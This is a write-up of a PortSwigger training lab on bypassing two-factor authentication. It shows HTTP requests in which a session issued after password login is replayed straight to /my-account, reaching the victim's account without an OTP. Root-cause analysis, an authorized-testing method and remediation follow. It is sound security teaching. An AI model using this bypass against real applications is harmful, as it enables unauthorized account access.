# Lab: 2FA Simple Bypass

**Difficulty:** Apprentice  
**Category:** Authentication – Multi-Factor Authentication (MFA) Bypass  
**Platform:** PortSwigger Web Security Academy  
**Status:** Solved

## 1. Vulnerability Overview

The application allowed a user to access protected account functionality after successfully completing only the primary authentication step (username and password), without completing the required second authentication factor (2FA).

Although the application redirected the user to the 2FA verification page, it failed to enforce 2FA completion when accessing the protected `/my-account` endpoint directly.

This allowed an attacker with valid credentials to bypass the second authentication factor entirely.

**Root cause:** The application issued a session after password verification but did not properly restrict protected resources while 2FA verification was still pending.

## 2. Credentials

| Account | Username | Password |
|---|---|---|
| Own account | `wiener` | `peter` |
| Target account | `carlos` | `montoya` |

The Wiener account was used initially to confirm the authenticated account endpoint. The actual bypass was performed against Carlos's account.

## 3. Initial Endpoint Identification

First, I logged into the Wiener account and completed the normal 2FA process.

After successful authentication, I captured the account request using Caido:

```http
GET /my-account?id=wiener HTTP/1.1
Host: YOUR-LAB.web-security-academy.net
Cookie: session=WIENER_SESSION
```

This confirmed that `/my-account` was the account page endpoint.

The request also revealed that the application could receive an account identifier through the `id` parameter.

## 4. Authentication Flow Analysis

Next, I logged in using Carlos's credentials.

### Step 1: Submit valid credentials

```http
POST /login HTTP/1.1
Host: YOUR-LAB.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=carlos&password=montoya
```

**Server response:**

```http
HTTP/1.1 302 Found
Location: /login2
Set-Cookie: session=CARLOS_SESSION; Secure; HttpOnly; SameSite=None
```

Important observations:

- The username and password were accepted.
- The application issued a new session cookie.
- The server redirected the browser to `/login2`.
- The authentication process was not supposed to be complete yet because 2FA was still pending.

**Important:** The session cookie in this response was different from the cookie sent with the original login request. The newly issued cookie was used for the subsequent testing.

### Step 2: Follow the 2FA redirect

I followed the redirect to `/login2` using the newly issued session cookie.

```http
GET /login2 HTTP/1.1
Host: YOUR-LAB.web-security-academy.net
Cookie: session=CARLOS_SESSION
```

**Server response:**

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

The response contained the following form:

```html
<form class=login-form method=POST>
    <label>Please enter your 4-digit security code</label>
    <input required type=text name=mfa-code>
    <button class=button type=submit> Login </button>
</form>
```

This confirmed that the application was still waiting for Carlos's 2FA verification code.

I did not submit any OTP.

## 5. Vulnerability Discovery — Direct Endpoint Access

At this point, I wanted to determine whether the application actually enforced 2FA completion before allowing access to protected resources.

Instead of submitting an OTP, I modified the request path in Caido.

**Original endpoint:**

```http
GET /login2 HTTP/1.1
```

**Modified endpoint:**

```http
GET /my-account HTTP/1.1
Host: YOUR-LAB.web-security-academy.net
Cookie: session=CARLOS_SESSION
```

I preserved Carlos's newly issued session cookie.

### Server response

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Cache-Control: no-cache
```

The response body contained:

```html
<h1>My Account</h1>

<div id=account-content>
    <p>Your username is: carlos</p>
    <p>Your email is:
        <span id="user-email">
            carlos@carlos-montoya.net
        </span>
    </p>
</div>
```

The application returned Carlos's protected account information even though I had never submitted his 2FA verification code.

The lab was marked as solved.

## 6. Additional Endpoint Verification

I also tested the account endpoint with an explicit account identifier:

```http
GET /my-account?id=carlos HTTP/1.1
Host: YOUR-LAB.web-security-academy.net
Cookie: session=CARLOS_SESSION
```

Both requests successfully accessed Carlos's account:

```text
/my-account
/my-account?id=carlos
```

### Why did both requests work?

The application could identify the authenticated account using the session cookie.

The `/my-account` request did not require an explicit account identifier because the application could associate the session with Carlos.

The `id=carlos` version also returned the same account in my testing.

**Important observation:** These results demonstrate that both URL variations were accepted. They do not independently establish whether the backend ignored the `id` parameter or validated it against the session identity.

The central security failure was that neither request required completed 2FA verification.

## 7. Root Cause Analysis

The application failed to distinguish between two authentication states:

1. Primary authentication completed.
2. Full authentication completed, including 2FA.

A secure application should maintain a distinction between these states.

In this lab, the server issued a session after successful password verification, but protected account functionality accepted that session without checking whether the second authentication factor had been verified.

The expected security logic should look conceptually like this:

```text
User submits username and password
             |
             v
     Validate credentials
             |
             v
      Credentials valid?
         /       \
       No         Yes
       |           |
     Reject    Create pending
                MFA session
                    |
                    v
             Verify MFA code
                    |
                    v
               MFA valid?
               /      \
             No        Yes
             |          |
           Reject    Grant full
                    authentication
                        |
                        v
                 Access protected
                    resources
```

The important requirement is that every protected endpoint must enforce the completed authentication state.

## 8. Real-World Impact

Depending on the application's functionality, this vulnerability could allow an attacker with valid primary credentials to:

- Access account information without completing MFA.
- View sensitive profile or personal information.
- Access protected application functionality.
- Modify account settings if the affected session has sufficient privileges.
- Potentially perform sensitive actions that MFA was intended to protect.

The actual impact depends on which endpoints accept the incompletely authenticated session.

In a real engagement, the impact should be validated against the application's exposed functionality and the affected user's permissions.

## 9. Real Engagement Testing Methodology

When testing MFA enforcement in an authorized security assessment:

1. Obtain authorization and use an approved test account.
2. Log in with valid primary credentials.
3. Capture the authentication response and identify the session cookie issued after password verification.
4. Follow the redirect to the MFA verification page without completing MFA.
5. Identify protected endpoints from normal application traffic.
6. Replay those requests using the pending-MFA session.
7. Observe whether the application returns protected account information or allows restricted actions.
8. Compare the results against a fully authenticated session to establish the difference.

Useful tools:

- **Caido:** Capture, intercept and replay authentication requests.
- **Burp Suite Repeater:** Manually modify and replay HTTP requests.
- **Browser Developer Tools:** Identify protected endpoints from application navigation and network traffic.

Do not assume that a successful HTTP `200 OK` alone proves a bypass. Verify the response content and confirm that the protected operation actually succeeded.

## 10. Remediation

- Maintain a server-side authentication state that distinguishes pending MFA from fully authenticated sessions.
- Enforce MFA completion on every protected endpoint.
- Do not treat successful password verification as sufficient authorization to access MFA-protected functionality.
- Consider issuing a restricted pre-authentication session and transitioning to a fully authenticated session only after successful MFA verification.
- Rotate the session identifier after completing MFA.
- Ensure sensitive operations cannot be performed using a pending-MFA session.

## 11. Key Learning Points

- A successful username/password validation does not mean the authentication process is complete.
- A session cookie may represent a partially authenticated state.
- Redirecting users to an MFA page does not itself enforce MFA security.
- Directly accessing protected endpoints is an important part of MFA testing.
- Test both endpoints that use session-based account identification and those that accept explicit account identifiers.
- Always verify actual protected content or functionality rather than relying only on HTTP status codes.

**Main takeaway:** MFA must be enforced server-side on every protected resource. A valid session issued after primary authentication must not automatically grant full access while second-factor verification is still pending.
